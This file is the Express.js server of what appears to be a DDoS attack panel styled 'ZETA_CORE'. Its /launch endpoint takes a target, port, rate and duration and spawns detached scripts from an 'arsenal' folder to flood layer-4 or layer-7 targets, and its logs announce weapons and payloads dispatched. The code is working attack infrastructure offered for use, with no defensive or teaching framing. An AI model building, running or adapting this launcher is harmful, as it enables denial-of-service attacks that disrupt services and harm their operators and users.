const express = require('express');
const bodyParser = require('body-parser');
const path = require('path');
const { spawn } = require('child_process');

const app = express();
const PORT = 3001;

app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/launch', (req, res) => {
    const { layer, target, port, duration, rps, method } = req.body;
    console.log('[ZETA_CORE] Received launch directive:', req.body);
    if (!layer || !target || !duration || !method) {
        return res.status(400).json({ success: false, message: 'FAILURE: Incomplete attack parameters.' });
    }
    const scriptPath = path.join(__dirname, 'arsenal', `${method}.js`);
    let args = [];
    if (layer === 4) {
        if (!port) return res.status(400).json({ success: false, message: 'FAILURE: Port is required for Layer 4.' });
        args = [scriptPath, target, port, duration];
    } else if (layer === 7) {
        if (!rps) return res.status(400).json({ success: false, message: 'FAILURE: RPS is required for Layer 7.' });
        args = [scriptPath, target, rps, duration];
    } else {
        return res.status(400).json({ success: false, message: 'FAILURE: Invalid layer.' });
    }
    console.log(`[ZETA_CORE] Dispatching weapon... SCRIPT: ${method}.js | ARGS: ${args.slice(1).join(' ')}`);
    try {
        const child = spawn('node', args, { detached: true, stdio: 'ignore' });
        child.on('error', (err) => console.error('[ZETA_FATAL] Failed to spawn attack process:', err));
        child.unref();
        res.json({ success: true, message: `COMMAND ACKNOWLEDGED. PAYLOAD DISPATCHED AT TARGET: ${target}` });
    } catch (error) {
        console.error('[ZETA_FATAL] Catastrophic failure during spawn:', error);
        res.status(500).json({ success: false, message: 'INTERNAL SYSTEM FAILURE. UNABLE TO LAUNCH.' });
    }
});

app.listen(PORT, () => {
    console.log(`[ZETA_CORE] Weapon system is online and listening on port ${PORT}. Awaiting your command.`);
});
